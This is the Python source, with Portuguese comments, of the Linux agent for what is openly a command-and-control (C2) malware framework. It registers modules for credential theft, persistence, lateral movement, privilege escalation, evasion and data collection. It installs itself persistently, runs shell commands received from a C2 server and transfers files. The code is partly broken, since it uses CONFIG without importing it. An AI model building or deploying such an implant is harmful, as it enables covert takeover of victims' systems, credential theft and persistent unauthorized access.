#!/usr/bin/env python3
"""
C2 Framework - Linux Agent Implementation
Concrete implementation of BaseAgent for Linux
"""
import abc
import asyncio
import os
import platform
import subprocess
import sys
import tempfile
from pathlib import Path
from typing import Dict, Any, Optional

sys.path.insert(0, str(Path(__file__).parent.parent.parent))

from agent_base import BaseAgent, AgentConfig, ModuleResult
from modules.linux.sysenum import module as sysenum_module
from modules.linux.creds import module as creds_module
from modules.linux.persist import module as persist_module
from modules.linux.lateral import module as lateral_module
from modules.linux.collect import module as collect_module
from modules.linux.c2net import module as c2net_module
from modules.linux.privesc import module as privesc_module
from modules.linux.evasion import module as evasion_module


class LinuxAgent(BaseAgent):
    """Agente C2 para Linux."""

    def __init__(self, config: AgentConfig):
        super().__init__(config)
        self._load_modules()

    def _load_modules(self):
        """Carrega módulos Linux."""
        modules = [
            sysenum_module,
            creds_module,
            persist_module,
            lateral_module,
            collect_module,
            c2net_module,
            privesc_module,
            evasion_module,
        ]
        for module in modules:
            self.register_module(module)

    async def install_persistence(self, method: str = None) -> bool:
        """Instala persistência no Linux."""
        method = method or CONFIG.persistence.linux_method
        payload = f"python3 {sys.argv[0]}"  # Self-persistence

        try:
            result = await self.execute_module("persist", {"action": "install", "method": method, "payload": payload})
            return result.success
        except Exception:
            return False

    async def remove_persistence(self) -> bool:
        """Remove persistência."""
        method = CONFIG.persistence.linux_method
        try:
            result = await self.execute_module("persist", {"action": "remove", "method": method})
            return result.success
        except Exception:
            return False

    async def check_persistence(self) -> bool:
        """Verifica se persistência está ativa."""
        try:
            result = await self.execute_module("persist", {"action": "enum"})
            return result.success
        except Exception:
            return False

    async def _download_file(self, path: str) -> Dict[str, Any]:
        """Download arquivo do sistema alvo (path confinement)."""
        # Confinar ao diretório permitido
        allowed_base = "/tmp"  # ou diretório de trabalho do agente
        target_path = os.path.normpath(path)

        # Verificar path traversal
        if not target_path.startswith(allowed_base) and not target_path.startswith("/tmp"):
            return {"error": "Path not allowed: path traversal attempt"}

        try:
            if not os.path.exists(target_path):
                return {"error": "File not found"}

            if not os.path.isfile(target_path):
                return {"error": "Not a file"}

            # Limite de tamanho
            size = os.path.getsize(target_path)
            if size > 100 * 1024 * 1024:  # 100MB
                return {"error": "File too large"}

            with open(target_path, "rb") as f:
                content = f.read()

            import base64
            return {
                "path": target_path,
                "size": size,
                "content_b64": base64.b64encode(content).decode(),
            }
        except Exception as e:
            return {"error": str(e)}

    async def _upload_file(self, path: str, data: str) -> Dict[str, Any]:
        """Upload arquivo para sistema alvo (path confinement)."""
        allowed_base = "/tmp"
        target_path = os.path.normpath(path)

        if not target_path.startswith(allowed_base):
            return {"error": "Path not allowed: path traversal attempt"}

        try:
            import base64
            content = base64.b64decode(data)

            # Criar diretório se não existe
            os.makedirs(os.path.dirname(target_path), exist_ok=True)

            with open(target_path, "wb") as f:
                f.write(content)

            return {"path": target_path, "size": len(content), "success": True}
        except Exception as e:
            return {"error": str(e)}

    async def _interactive_shell(self, cmd: str) -> Dict[str, Any]:
        """Shell interativo (não implementado totalmente)."""
        return await self._exec_command(cmd, shell=True)


def create_agent_config(server_host: str, server_port: int, agent_id: int,
                        ca_pem: str, cert_pem: str, key_pem: str,
                        hmac_key: bytes, session_key: bytes) -> AgentConfig:
    """Factory para criar configuração do agente."""
    return AgentConfig(
        agent_id=agent_id,
        server_host=server_host,
        server_port=server_port,
        cert_pem=cert_pem,
        key_pem=key_pem,
        ca_pem=ca_pem,
        hmac_key=hmac_key,
        session_key=session_key,
    )


async def main():
    """Entry point para execução direta do agente."""
    import argparse

    parser = argparse.ArgumentParser(description="C2 Linux Agent")
    parser.add_argument("--server", required=True, help="C2 server host:port")
    parser.add_argument("--cert", required=True, help="Agent certificate PEM file")
    parser.add_argument("--key", required=True, help="Agent private key PEM file")
    parser.add_argument("--ca", required=True, help="CA certificate PEM file")
    parser.add_argument("--agent-id", type=int, default=1, help="Agent ID")
    args = parser.parse_args()

    server_host, server_port = args.server.split(":")
    server_port = int(server_port)

    with open(args.cert, "r") as f:
        cert_pem = f.read()
    with open(args.key, "r") as f:
        key_pem = f.read()
    with open(args.ca, "r") as f:
        ca_pem = f.read()

    # Generate keys (in production, these would come from server during provisioning)
    from crypto import CRYPTO
    hmac_key = CRYPTO.generate_agent_key(args.agent_id)
    session_key = CRYPTO.generate_session_key(args.agent_id)

    config = create_agent_config(server_host, server_port, args.agent_id,
                                 ca_pem, cert_pem, key_pem, hmac_key, session_key)

    agent = LinuxAgent(config)

    if await agent.connect():
        await agent.process_commands()
    else:
        print("Failed to connect to C2 server")
        sys.exit(1)


if __name__ == "__main__":
    asyncio.run(main())